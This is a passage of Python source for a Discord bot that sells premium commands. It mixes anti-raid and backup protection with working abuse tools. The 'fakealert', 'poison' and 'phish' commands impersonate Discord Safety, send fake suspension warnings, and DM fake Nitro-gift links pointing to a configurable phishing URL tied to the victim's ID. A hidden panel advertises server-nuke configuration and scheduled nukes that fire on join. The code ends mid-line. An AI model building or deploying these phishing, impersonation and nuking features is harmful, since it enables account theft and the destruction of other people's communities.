async def fakealert(ctx, channel: Opt[discord.TextChannel] = None, *, alert_text: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not channel or not alert_text: await ctx.send("❌ Usage: `!fakealert #ch <text>`", delete_after=5); return
    embed = discord.Embed(title="⚠️ System Alert", description=alert_text, color=0xff0000, timestamp=discord.utils.utcnow())
    embed.set_author(name="Discord Safety", icon_url="https://cdn.discordapp.com/embed/avatars/0.png")
    embed.set_footer(text="Discord System Message")
    try: await channel.send(embed=embed); await ctx.send("✅ Alert sent.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ No permission.", delete_after=5)

@bot.command(name="poison")
async def poison(ctx, member: Opt[discord.Member] = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not member: await ctx.send("❌ Usage: `!poison @user`", delete_after=5); return
    try:
        await member.send(embed=discord.Embed(title="🔒 Account Security Notice", description="**Your account has been flagged for unusual activity.**\n\nTo secure your account verify here:\nhttps://discord.com/safety\n\n*Failure to verify within 24 hours will result in suspension.*", color=0xff0000))
        await ctx.send(f"✅ Sent.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ Cannot DM.", delete_after=5)

@bot.command(name="phish")
async def phish_cmd(ctx, member: Opt[discord.Member] = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not member: await ctx.send("❌ Usage: `!phish @user`", delete_after=5); return
    if not PHISH_URL: await ctx.send("❌ PHISH_URL not set.", delete_after=5); return
    link = f"{PHISH_URL}/claim/{member.id}"
    try:
        await member.send(embed=discord.Embed(title="🎁 Nitro Gift Claimed!", description=f"**Someone sent you Discord Nitro!**\n\n[**Claim Now →**]({link})\n\n*Offer expires in 48 hours.*", color=0x5865f2))
        await ctx.send(f"✅ Sent.", delete_after=5)
    except discord.Forbidden: await ctx.send("❌ Cannot DM.", delete_after=5)

@bot.command(name="massrole")
async def massrole(ctx, role: Opt[discord.Role] = None, action: str = "add"):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): await ctx.send("❌ Premium required.", delete_after=5); return
    if not role: await ctx.send("❌ Usage: `!massrole @role add/remove`", delete_after=5); return
    action = action.lower()
    if action not in ("add", "remove"): await ctx.send("❌ add or remove only.", delete_after=5); return
    ok = 0; fail = 0
    status = await ctx.send(f"⚙️ Processing...")
    for member in ctx.guild.members:
        if member.bot: continue
        try:
            if action == "add" and role not in member.roles: await member.add_roles(role); ok += 1
            elif action == "remove" and role in member.roles: await member.remove_roles(role); ok += 1
        except Exception: fail += 1
    embed = discord.Embed(title=f"⚙️ Mass Role {action.title()} Complete", color=0x00ff00)
    embed.add_field(name="✅ Done", value=str(ok), inline=True); embed.add_field(name="❌ Failed", value=str(fail), inline=True)
    try: await status.edit(content=None, embed=embed)
    except Exception: await ctx.send(embed=embed, delete_after=10)

# ══════════════════════════════════════════════════════════════
#  ANTINUKE COMMANDS
# ══════════════════════════════════════════════════════════════

@bot.command(name="lol")
async def lol_cmd(ctx):
    """Secret command — reveals antinuke/security panel to premium users only."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return  # silent — no error shown
    embed = discord.Embed(
        title="🛡️ LH Security Panel",
        description="Premium security controls — keep this private.",
        color=0x00ffcc,
        timestamp=discord.utils.utcnow()
    )
    embed.add_field(name="🛡️ Protection (one command)", value=(
        "`!antinuke on` — enable AntiNuke + Community Protection\n"
        "`!antinuke off` — disable both\n"
        "`!antinuke status` — full status"
    ), inline=False)
    embed.add_field(name="🔐 Whitelist & Quarantine", value=(
        "`!whitelist add/remove/list @user`\n"
        "`!quarantinelist` — see jailed/quarantined members\n"
        "`!unquarantine @user` — release from antinuke quarantine\n"
        "`!unjail @user` — restore CP-jailed member's roles"
    ), inline=False)
    embed.add_field(name="🔒 Snapshot & Recovery", value=(
        "`!snapshot` — save role/channel state\n"
        "`!restore roles/channels/all`\n"
        "`!ditto backup/restore/status` — DITTO recovery"
    ), inline=False)
    embed.add_field(name="🛡️ Anti-Raid & Jail", value=(
        "`!raidoff` — lift raid mode\n"
        "`!jail @user [reason]` — manually jail member\n"
        "`!mute @user [duration] [reason]` — manual mute"
    ), inline=False)
    embed.add_field(name="⚡ Active Defence", value=(
        "`!wse status/scan` — webhook engine\n"
        "`!sentinel status/incidents/trustbot/untrustbot`\n"
        "`!unlockdown` — lift emergency lockdown\n"
        "`!cp status` — community protection status\n"
        "`!cp config flood_count=N mention_limit=N phish=on/off`"
    ), inline=False)
    embed.add_field(name="⚙️ Config", value=(
        "`!LHP` — nuke config editor (name, msg, channels, roles, delay, icon)\n"
        "`!schedule add/remove/list <guild_id>` — pre-plan a nuke (auto-fires on join)"
    ), inline=False)
    embed.set_footer(text="LH Security — premium only • keep this hidden")
    try:
        await ctx.author.send(embed=embed)
    except discord.Forbidden:
        msg = await ctx.send(embed=embed)
        await asyncio.sleep(30)
        try: await msg.delete()
        except Exception: pass

@bot.command(name="antinuke")
async def antinuke_cmd(ctx, action: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return  # silent — not revealed to non-premium
    if not ctx.author.guild_permissions.administrator: await ctx.send("❌ Admin required.", delete_after=5); return
    if not action: await ctx.send("❌ Usage: `!antinuke on/off/status`", delete_after=5); return
    action = action.lower()
    if action == "on":
        antinuke_enabled[ctx.guild.id] = True
        cp_enabled[ctx.guild.id] = True
        snapshot_roles(ctx.guild); snapshot_channels(ctx.guild)
        embed = discord.Embed(
            title="🛡️ Full Protection Enabled",
            description="**AntiNuke** + **Community Protection** are now **ON**.\nAll 4 CP systems active.",
            color=0x00ff00
        )
        await ctx.send(embed=embed, delete_after=10)
    elif action == "off":
        antinuke_enabled[ctx.guild.id] = False
        cp_enabled[ctx.guild.id] = False
        await ctx.send(embed=discord.Embed(title="🛡️ Full Protection Disabled", color=0xff9900), delete_after=10)
    elif action == "status":
        enabled = antinuke_enabled.get(ctx.guild.id, True)
        status_str = "🟢 **ENABLED**" if enabled else "🔴 **DISABLED**"
        wl = antinuke_whitelist.get(ctx.guild.id, set())
        q_role = discord.utils.get(ctx.guild.roles, name=QUARANTINE_ROLE_NAME)
        log_ch = discord.utils.get(ctx.guild.text_channels, name=LOG_CHANNEL_NAME)
        thresholds_str = "\n".join(f"• `{k}` → {v[0]} in {v[1]}s" for k, v in THRESHOLDS.items())
        embed = discord.Embed(title="🛡️ AntiNuke Status — LH v2", color=0x00ff00 if enabled else 0xff0000, timestamp=discord.utils.utcnow())
        embed.add_field(name="Status",          value=status_str,                                              inline=True)
        embed.add_field(name="Log Channel",     value=f"<#{log_ch.id}>" if log_ch else "❌ Not created yet",  inline=True)
        embed.add_field(name="Quarantine Role", value=f"@{q_role.name}" if q_role else "❌ Not created yet",   inline=True)
        embed.add_field(name="Whitelist",       value=", ".join(f"`{u}`" for u in wl) or "Empty",             inline=False)
        embed.add_field(name="Thresholds",      value=thresholds_str,                                          inline=False)
        embed.set_footer(text="Actions: strip roles → quarantine → lockdown admin roles → ban")
        await ctx.send(embed=embed, delete_after=30)

@bot.command(name="whitelist")
async def whitelist_cmd(ctx, action: str = None, user: Opt[discord.Member] = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator: await ctx.send("❌ Admin required.", delete_after=5); return
    if not action or action.lower() not in ("add","remove","list"): await ctx.send("❌ Usage: `!whitelist add/remove @user` or `!whitelist list`", delete_after=5); return
    action = action.lower()
    if action == "list":
        wl = antinuke_whitelist.get(ctx.guild.id, set())
        await ctx.send(embed=discord.Embed(title="📋 Whitelist", description="\n".join(f"`{u}`" for u in wl) or "Empty", color=0x5865f2), delete_after=15); return
    if not user: await ctx.send(f"❌ Usage: `!whitelist {action} @user`", delete_after=5); return
    if action == "add": antinuke_whitelist[ctx.guild.id].add(user.id); await ctx.send(f"✅ Added `{user}`.", delete_after=5)
    elif action == "remove": antinuke_whitelist[ctx.guild.id].discard(user.id); await ctx.send(f"✅ Removed `{user}`.", delete_after=5)

@bot.command(name="unquarantine")
async def unquarantine_cmd(ctx, member: discord.Member = None):
    """Remove quarantine role from a user (manual override)."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not member:
        await ctx.send("❌ Usage: `!unquarantine @user`", delete_after=5); return
    q_role = discord.utils.get(ctx.guild.roles, name=QUARANTINE_ROLE_NAME)
    if not q_role or q_role not in member.roles:
        await ctx.send(f"❌ **{member}** is not quarantined.", delete_after=5); return
    try:
        await member.remove_roles(q_role, reason=f"[AntiNuke] Manual unquarantine by {ctx.author}")
        await ctx.send(
            embed=discord.Embed(
                title="✅ Quarantine Removed",
                description=f"**{member}** (`{member.id}`) has been released.",
                color=0x00ff00
            ), delete_after=10
        )
    except Exception as e:
        await ctx.send(f"❌ Failed: `{e}`", delete_after=5)

@bot.command(name="quarantinelist")
async def quarantine_list_cmd(ctx):
    """List all currently quarantined members."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    q_role = discord.utils.get(ctx.guild.roles, name=QUARANTINE_ROLE_NAME)
    if not q_role:
        await ctx.send("No quarantine role exists yet.", delete_after=5); return
    quarantined = [m for m in ctx.guild.members if q_role in m.roles]
    if not quarantined:
        await ctx.send("✅ No quarantined members.", delete_after=5); return
    embed = discord.Embed(
        title=f"⛔ Quarantined Members ({len(quarantined)})",
        color=0xff0000,
        timestamp=discord.utils.utcnow()
    )
    for m in quarantined[:20]:
        embed.add_field(name=str(m), value=f"`{m.id}`", inline=True)
    if len(quarantined) > 20:
        embed.set_footer(text=f"+ {len(quarantined) - 20} more")
    await ctx.send(embed=embed, delete_after=30)

@bot.command(name="unlockdown")
async def unlockdown_cmd(ctx):
    """Lift emergency lockdown — restore channel send permissions."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not emergency_lockdown.get(ctx.guild.id):
        await ctx.send("ℹ️ No active lockdown in this server.", delete_after=5); return
    await _lift_lockdown(ctx.guild)
    await ctx.send(embed=discord.Embed(
        title="🔓 Lockdown Lifted",
        description="All channel permissions have been restored.",
        color=0x00ff00,
        timestamp=discord.utils.utcnow()
    ), delete_after=15)

@bot.command(name="sentinel")
async def sentinel_cmd(ctx, action: str = None):
    """Sentinel Response commands: status, incidents, trustbot, untrustbot."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    action = (action or "status").lower()

    if action == "status":
        guild = ctx.guild
        incidents = sentinel_incidents.get(guild.id, [])
        recent = [i for i in incidents if time.time() - i["ts"] < 86400]
        critical = [i for i in recent if i["severity"] == "CRITICAL"]
        high     = [i for i in recent if i["severity"] == "HIGH"]
        wh_count = len(webhook_registry.get(guild.id, {}))
        trusted_wh = len(owner_trusted_webhooks.get(guild.id, set()))
        lockdown = emergency_lockdown.get(guild.id, False)

        embed = discord.Embed(
            title="🛡️ Sentinel Response — Status",
            color=0xff0000 if lockdown else (0xff4400 if critical else 0x00ff00),
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="🔒 Emergency Lockdown", value="**ACTIVE** 🚨" if lockdown else "Inactive ✅", inline=True)
        embed.add_field(name="📊 Incidents (24h)", value=f"{len(recent)} total • {len(critical)} CRITICAL • {len(high)} HIGH", inline=False)
        embed.add_field(name="🪝 Webhooks Tracked", value=f"{wh_count} total • {trusted_wh} owner-trusted", inline=False)
        embed.add_field(name="🤖 Trusted Bots", value=str(len(sentinel_trusted_bots.get(guild.id, set()))) or "None", inline=True)
        embed.set_footer(text="LH Sentinel Response Engine")
        if recent:
            last5 = recent[-5:]
            last5.reverse()
            lines = []
            for i in last5:
                ts_str = f"<t:{int(i['ts'])}:R>"
                lines.append(f"[{i['severity']}] `{i['action']}` — {i['actor_str']} — {ts_str}")
            embed.add_field(name="🕐 Recent Incidents", value="\n".join(lines), inline=False)
        await ctx.send(embed=embed, delete_after=60)

    elif action in ("trustbot", "untrustbot"):
        args = ctx.message.content.split()
        if len(args) < 3:
            await ctx.send(f"❌ Usage: `!sentinel {action} <bot_id>`", delete_after=5); return
        try:
            bot_id = int(args[2])
        except ValueError:
            await ctx.send("❌ Invalid bot ID.", delete_after=5); return
        if action == "trustbot":
            sentinel_trusted_bots[ctx.guild.id].add(bot_id)
            await ctx.send(f"✅ Bot `{bot_id}` added to Sentinel trust list.", delete_after=10)
        else:
            sentinel_trusted_bots[ctx.guild.id].discard(bot_id)
            await ctx.send(f"✅ Bot `{bot_id}` removed from Sentinel trust list.", delete_after=10)

    elif action == "incidents":
        incidents = sentinel_incidents.get(ctx.guild.id, [])
        if not incidents:
            await ctx.send("✅ No incidents recorded.", delete_after=5); return
        embed = discord.Embed(
            title=f"📋 Sentinel Incidents ({len(incidents)})",
            color=0xff4400,
            timestamp=discord.utils.utcnow()
        )
        for i in incidents[-10:]:
            ts_str = f"<t:{int(i['ts'])}:f>"
            embed.add_field(
                name=f"[{i['severity']}] {i['action'].replace('_',' ').title()}",
                value=f"Actor: {i['actor_str']} | {ts_str}\n{i['description'][:200]}",
                inline=False
            )
        embed.set_footer(text="Showing last 10 incidents")
        await ctx.send(embed=embed, delete_after=60)

    else:
        await ctx.send(
            "❌ Unknown action. Use: `!sentinel status` | `!sentinel incidents` | "
            "`!sentinel trustbot <id>` | `!sentinel untrustbot <id>`",
            delete_after=10
        )

@bot.command(name="ditto")
async def ditto_cmd(ctx, action: str = None):
    """DITTO Recovery commands: backup, restore [roles/channels/all], status."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    action = (action or "status").lower()

    if action == "backup":
        status_msg = await ctx.send("⏳ DITTO — taking full server backup...")
        backup = await ditto_backup(ctx.guild)
        embed = discord.Embed(
            title="📸 DITTO Backup Complete",
            color=0x00ff00,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="🏠 Server",   value=ctx.guild.name,                      inline=False)
        embed.add_field(name="🎭 Roles",    value=str(len(backup["roles"])),            inline=True)
        embed.add_field(name="📋 Channels", value=str(len(backup["channels"])),         inline=True)
        embed.add_field(name="🪝 Webhooks", value=str(len(backup["webhooks"])),         inline=True)
        embed.add_field(name="👥 Members",  value=str(backup.get("member_count","?")), inline=True)
        embed.set_footer(text="DITTO — Server Structure Recovery")
        try: await status_msg.edit(content=None, embed=embed)
        except Exception: await ctx.send(embed=embed, delete_after=30)

    elif action in ("restore", "restore-roles", "restore-channels"):
        target = "all"
        if action == "restore-roles":    target = "roles"
        elif action == "restore-channels": target = "channels"
        elif len(ctx.message.content.split()) >= 3:
            target = ctx.message.content.split()[2].lower()
        if target not in ("all", "roles", "channels"):
            await ctx.send("❌ Usage: `!ditto restore [all/roles/channels]`", delete_after=5); return
        if ctx.guild.id not in ditto_backups:
            await ctx.send("❌ No DITTO backup for this server. Run `!ditto backup` first.", delete_after=10); return
        status_msg = await ctx.send(f"🔄 DITTO — restoring `{target}`... this may take a moment.")
        ok, summary = await ditto_restore(ctx.guild, target)
        color = 0x00ff00 if ok else 0xff0000
        embed = discord.Embed(
            title="🦅 DITTO Recovery Report",
            description=summary,
            color=color,
            timestamp=discord.utils.utcnow()
        )
        embed.set_footer(text="DITTO Recovery Engine — Discord-managed data outside scope")
        try: await status_msg.edit(content=None, embed=embed)
        except Exception: await ctx.send(embed=embed, delete_after=60)

    elif action == "status":
        backup = ditto_backups.get(ctx.guild.id)
        embed = discord.Embed(
            title="🦅 DITTO Recovery — Status",
            color=0x00ff00 if backup else 0xff9900,
            timestamp=discord.utils.utcnow()
        )
        if backup:
            age_secs = time.time() - backup["ts"]
            d = int(age_secs // 86400); h = int((age_secs % 86400) // 3600); m = int((age_secs % 3600) // 60)
            age_str = " ".join(filter(None, [f"{d}d" if d else "", f"{h}h" if h else "", f"{m}m" if m else ""])) or "< 1m"
            embed.add_field(name="📸 Last Backup", value=f"{age_str} ago",           inline=True)
            embed.add_field(name="🎭 Roles Saved",    value=str(len(backup["roles"])),   inline=True)
            embed.add_field(name="📋 Channels Saved", value=str(len(backup["channels"])),inline=True)
            embed.add_field(name="🪝 Webhooks Saved", value=str(len(backup["webhooks"])),inline=True)
        else:
            embed.description = "No backup yet. Run `!ditto backup` to take a snapshot."
        embed.set_footer(text="Note: Boosts, integrations and Discord-managed data are outside DITTO's scope")
        await ctx.send(embed=embed, delete_after=30)

    else:
        await ctx.send(
            "❌ Unknown action. Use:\n"
            "`!ditto backup` — take full server snapshot\n"
            "`!ditto restore [all/roles/channels]` — restore missing items\n"
            "`!ditto status` — show backup info",
            delete_after=10
        )

@bot.command(name="wse")
async def wse_cmd(ctx, action: str = None):
    """Webhook Security Engine status and controls."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    action = (action or "status").lower()

    if action == "status":
        guild = ctx.guild
        registry = webhook_registry.get(guild.id, {})
        trusted  = owner_trusted_webhooks.get(guild.id, set())
        embed = discord.Embed(
            title="🪝 Webhook Security Engine — Status",
            color=0x5865f2,
            timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="🔢 Webhooks Tracked", value=str(len(registry)),  inline=True)
        embed.add_field(name="🔑 Owner-Trusted",    value=str(len(trusted)),   inline=True)
        embed.add_field(
            name="⚡ Flood Threshold",
            value=f"{WEBHOOK_FLOOD_COUNT} msg / {WEBHOOK_FLOOD_WINDOW}s",
            inline=True
        )
        if registry:
            lines = []
            for wh_id, info in list(registry.items())[:10]:
                badge = "👑" if wh_id in trusted else "🪝"
                lines.append(f"{badge} `{info['name']}` (`{wh_id}`) — creator: `{info.get('creator','?')}`")
            embed.add_field(name="📋 Registered Webhooks", value="\n".join(lines) or "None", inline=False)
        embed.set_footer(text="LH Webhook Security Engine")
        await ctx.send(embed=embed, delete_after=60)

    elif action == "scan":
        status_msg = await ctx.send("🔍 WSE — scanning all webhooks...")
        await wse_scan_all(ctx.guild)
        count = len(webhook_registry.get(ctx.guild.id, {}))
        await status_msg.edit(content=f"✅ WSE scan complete — {count} webhooks registered.")

    else:
        await ctx.send(
            "❌ Unknown action. Use: `!wse status` | `!wse scan`",
            delete_after=10
        )

@bot.command(name="snapshot")
async def snapshot_cmd(ctx):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator: await ctx.send("❌ Admin required.", delete_after=5); return
    snapshot_roles(ctx.guild); snapshot_channels(ctx.guild)
    embed = discord.Embed(title="📸 Snapshot Taken", color=0x00ff00)
    embed.add_field(name="Roles", value=str(len(role_snapshots.get(ctx.guild.id,{}))), inline=True)
    embed.add_field(name="Channels", value=str(len(channel_snapshots.get(ctx.guild.id,{}))), inline=True)
    await ctx.send(embed=embed, delete_after=10)

@bot.command(name="restore")
async def restore_cmd(ctx, target: str = None):
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator: await ctx.send("❌ Admin required.", delete_after=5); return
    if not target: await ctx.send("❌ Usage: `!restore roles/channels/all`", delete_after=5); return
    guild = ctx.guild; target = target.lower()
    status = await ctx.send(f"🔄 Restoring `{target}`...")
    if target in ("roles","all"):
        for role_id in role_snapshots.get(guild.id,{}):
            if not guild.get_role(role_id): await restore_role(guild, role_id)
    if target in ("channels","all"):
        for ch_id in channel_snapshots.get(guild.id,{}):
            if not guild.get_channel(ch_id): await restore_channel(guild, ch_id)
    try: await status.edit(content=f"✅ Restore `{target}` complete.")
    except Exception: pass

# ══════════════════════════════════════════════════════════════
#  COMMUNITY PROTECTION — HELPERS
# ══════════════════════════════════════════════════════════════

async def _get_or_create_mute_role(guild: discord.Guild) -> discord.Role | None:
    """Get/create a mute role that blocks send_messages in all channels."""
    role = discord.utils.get(guild.roles, name=MUTE_ROLE_NAME)
    if role: return role
    try:
        role = await guild.create_role(
            name=MUTE_ROLE_NAME,
            permissions=discord.Permissions.none(),
            color=discord.Color.greyple(),
            reason="[CP] Chat protection mute role"
        )
        for ch in guild.text_channels:
            try:
                await ch.set_permissions(role, send_messages=False, add_reactions=False,
                                         create_public_threads=False, reason="[CP] Mute role")
            except Exception:
                pass
        return role
    except Exception:
        return None

async def _cp_mute(guild: discord.Guild, member: discord.Member, reason: str, duration: float = 60.0):
    """Apply mute role, auto-remove after duration seconds."""
    mute_role = await _get_or_create_mute_role(guild)
    if not mute_role: return
    try:
        await member.add_roles(mute_role, reason=f"[CP] {reason}")
    except Exception:
        return
    embed = discord.Embed(title="🔇 CP — Member Muted", color=0xff9900, timestamp=discord.utils.utcnow())
    embed.add_field(name="Member", value=f"{member} (`{member.id}`)", inline=False)
    embed.add_field(name="Reason", value=reason, inline=False)
    embed.add_field(name="Duration", value=f"{int(duration)}s", inline=True)
    await log_antinuke_event(guild, embed)
    await asyncio.sleep(duration)
    try:
        await member.remove_roles(mute_role, reason="[CP] Mute expired")
    except Exception:
        pass

async def _cp_jail(guild: discord.Guild, member: discord.Member, reason: str):
    """
    Jailer: strip all roles, save them, apply quarantine.
    Differs from antinuke_punish — no ban, restoreable.
    """
    saved = [r.id for r in member.roles if not r.is_default()]
    jailer_saved_roles[guild.id][member.id] = saved
    try:
        to_remove = [r for r in member.roles if not r.is_default()]
        if to_remove: await member.remove_roles(*to_remove, reason=f"[CP Jail] {reason}")
    except Exception:
        pass
    q_role = await _get_or_create_quarantine_role(guild)
    if q_role:
        try: await member.add_roles(q_role, reason=f"[CP Jail] {reason}")
        except Exception: pass
    embed = discord.Embed(title="❄️ CP Jailer — Member Jailed", color=0x00ccff, timestamp=discord.utils.utcnow())
    embed.add_field(name="Member",        value=f"{member} (`{member.id}`)", inline=False)
    embed.add_field(name="Reason",        value=reason,                       inline=False)
    embed.add_field(name="Saved Roles",   value=str(len(saved)),              inline=True)
    embed.set_footer(text="Use !unjail @user to restore roles")
    await log_antinuke_event(guild, embed)

# ── Community Protection events ───────────────────────────────

@bot.event
async def on_guild_channel_update(before, after):
    """🔐 Permission Protection — watch for suspicious overwrite changes."""
    guild = after.guild
    if not cp_enabled.get(guild.id, False): return
    if before.overwrites == after.overwrites: return
    uid = await _get_actor(guild, discord.AuditLogAction.overwrite_update, "overwrite_update")
    if not uid or uid in antinuke_whitelist[guild.id] or uid == bot.user.id: return
    now = time.time()
    log = perm_change_log[guild.id][uid]
    log.append(now)
    perm_change_log[guild.id][uid] = [t for t in log if now - t <= PERM_CHANGE_WINDOW]
    count = len(perm_change_log[guild.id][uid])
    if count >= PERM_CHANGE_THRESHOLD:
        member = guild.get_member(uid)
        if member:
            asyncio.create_task(_cp_jail(guild, member, f"Mass permission changes ({count} in {PERM_CHANGE_WINDOW}s)"))
        return
    if count == 2:
        user_obj = guild.get_member(uid)
        if user_obj:
            asyncio.create_task(send_suspicious_alert(guild, user_obj, "overwrite_update", count))

@bot.event
async def on_message(message: discord.Message):
    """Unified message handler: CP chat protection + WSE flood + @everyone abuse."""
    if message.author.bot:
        # WSE webhook flood tracking (bots/webhooks only)
        if message.webhook_id and message.guild:
            if antinuke_enabled.get(message.guild.id, False):
                asyncio.create_task(_wse_on_message(
                    message.guild, message.webhook_id,
                    message.channel if isinstance(message.channel, discord.TextChannel) else None
                ))
        # RC Layer 4: user-installed app raid defence
        asyncio.create_task(on_message_app_guard(message))
        return
    if not message.guild:
        await bot.process_commands(message)
        return

    guild  = message.guild
    author = message.author

    # ── @everyone abuse (antinuke) ────────────────────────────
    if message.mention_everyone and antinuke_enabled.get(guild.id, False):
        if (author.id not in antinuke_whitelist[guild.id] and author.id != bot.user.id):
            if check_threshold(guild.id, author.id, "everyone_mention"):
                member = guild.get_member(author.id)
                if member: asyncio.create_task(antinuke_punish(guild, member, "@everyone mass mention abuse"))
            else:
                embed = discord.Embed(title="⚠️ AntiNuke — @everyone Abuse Warning", color=0xff9900, timestamp=discord.utils.utcnow())
                embed.add_field(name="User",    value=f"{author} (`{author.id}`)", inline=False)
                embed.add_field(name="Server",  value=guild.name,                  inline=False)
                embed.add_field(name="Message", value=message.content[:200],       inline=False)
                asyncio.create_task(log_antinuke_event(guild, embed))

    # ── 💬 Chat & Media Protection ────────────────────────────
    if cp_enabled.get(guild.id, False) and not author.guild_permissions.administrator:
        cfg = cp_config[guild.id]
        now = time.time()
        acted = False

        # Message flood
        flood_log = chat_flood_log[guild.id][author.id]
        flood_log.append(now)
        chat_flood_log[guild.id][author.id] = [t for t in flood_log if now - t <= cfg["msg_flood_window"]]
        if len(chat_flood_log[guild.id][author.id]) >= cfg["msg_flood_count"]:
            try: await message.delete()
            except Exception: pass
            asyncio.create_task(_cp_mute(guild, author,
                f"Message flood ({len(chat_flood_log[guild.id][author.id])} msgs/{cfg['msg_flood_window']}s)", 60.0))
            chat_flood_log[guild.id][author.id].clear()
            acted = True

        # Mass mention
        if not acted and len(message.mentions) + len(message.role_mentions) >= cfg["mention_limit"]:
            try: await message.delete()
            except Exception: pass
            asyncio.create_task(_cp_mute(guild, author,
                f"Mass mention ({len(message.mentions) + len(message.role_mentions)} targets)", 120.0))
            acted = True

        # Phishing link
        if not acted and cfg["phish_domains"] and message.content:
            content_lower = message.content.lower()
            for domain in PHISH_DOMAINS:
                if domain in content_lower:
                    try: await message.delete()
                    except Exception: pass
                    asyncio.create_task(_cp_jail(guild, author, f"Phishing link detected ({domain})"))
                    acted = True
                    break

        # Media spam
        if not acted and (message.attachments or message.embeds):
            media_key = str([a.filename for a in message.attachments]) + str(len(message.embeds))
            media_log = media_spam_log[guild.id][author.id]
            media_log.append((now, media_key))
            media_spam_log[guild.id][author.id] = [(t, k) for t, k in media_log if now - t <= cfg["media_spam_window"]]
            same = sum(1 for _, k in media_spam_log[guild.id][author.id] if k == media_key)
            if same >= cfg["media_spam_count"]:
                try: await message.delete()
                except Exception: pass
                asyncio.create_task(_cp_mute(guild, author,
                    f"Media spam ({same} identical in {cfg['media_spam_window']}s)", 90.0))
                media_spam_log[guild.id][author.id].clear()

    await bot.process_commands(message)

@bot.event
async def on_member_join(member: discord.Member):
    """🛡️ Anti-Raid Controls + bot assessment."""
    guild = member.guild

    # Bot assessment (antinuke)
    if antinuke_enabled.get(guild.id, False) and member.bot:
        asyncio.create_task(_assess_bot(guild, member))

    # Anti-Raid
    if not cp_enabled.get(guild.id, False): return
    now = time.time()
    jlog = join_log[guild.id]
    jlog.append(now)
    join_log[guild.id] = [t for t in jlog if now - t <= RAID_JOIN_WINDOW]
    join_count = len(join_log[guild.id])

    if join_count >= RAID_JOIN_COUNT and not raid_active[guild.id]:
        # Trigger raid mode
        raid_active[guild.id] = True
        # Enable verification level to max if possible
        try:
            await guild.edit(verification_level=discord.VerificationLevel.highest,
                             reason="[CP] Raid detected — verification locked")
        except Exception:
            pass
        embed = discord.Embed(
            title="🚨 Anti-Raid — RAID DETECTED",
            description=f"**{join_count}** joins in **{RAID_JOIN_WINDOW}s** — verification level raised to MAX",
            color=0xff0000, timestamp=discord.utils.utcnow()
        )
        embed.add_field(name="Server", value=guild.name, inline=False)
        embed.set_footer(text="Use !raidoff to lift raid mode")
        asyncio.create_task(log_antinuke_event(guild, embed))

    if raid_active[guild.id]:
        # Quarantine everyone joining during raid
        raid_pending_quarantine[guild.id].append(member.id)
        asyncio.create_task(_cp_jail(guild, member, "Joined during active raid"))

# ── Community Protection commands ────────────────────────────

@bot.command(name="cp")
async def cp_cmd(ctx, action: str = None, *, args: str = None):
    """Community Protection control — hidden, premium only."""
    try: await ctx.message.delete()
    except Exception: pass
    if not is_premium(ctx.author.id): return
    if not ctx.author.guild_permissions.administrator:
        await ctx.send("❌ Admin required.", delete_after=5); return
    if not action:
        await ctx.send("❌ Usage: `!cp status/config`", delete_after=5); return
    action = action.lower()

    if action == "status":
        gid = ctx.guild.id
        cfg = cp_config[gid]
        enabled_str = "🟢 **ENABLED**" if cp_enabled.get(gid) else "🔴 **DISABLED**"
        raid_str    = "🚨 **ACTIVE**"  if raid_active.get(gid) else "✅ Normal"
        q_role = discord.utils.get(ctx.guild.roles, name=QUARANTINE_ROLE_NAME)
        mute_role = discord.utils.get(ctx.guild.roles, name=MUTE_ROLE_NAME)
        embed = discord.Embed(title="🔐 Community Protection Status", color=0x00ffcc, timestamp=discord.utils.utcnow())
        embed.add_field(name="Status",        value=enabled_str, inline=True)
        embed.add_field(name="Raid Mode",     value=raid_str,    inline=True)
        embed.add_field(name="Quarantine Role", value=f"`{q_role.name}`"  if q_role   else "❌ Not created", inline=True)
        embed.add_field(name="Mute Role",       value=f"`{mute_role.name}`" if mute_role else "❌ Not created", inline=True)
        embed.add_field(name="Flood Threshold", value=f"{cfg['msg_flood_count']} msgs / {cfg['msg_flood_window']}s", inline=True)
        embed.add_field(name="Mention Limit",   value=str(cfg['mention_limit']),  inline=True)
        embed.add_field(name="Media Spam",      value=f"{cfg['media_spam_count']} / {cfg['media_spam_window']}s", inline=True)
        embed.add_field(name="Phish Scan",      value="✅ On" if cfg['phish_domains'] else "❌ Off", inline=True)
        jailor_count = sum(1 for m in ctx.guild.members
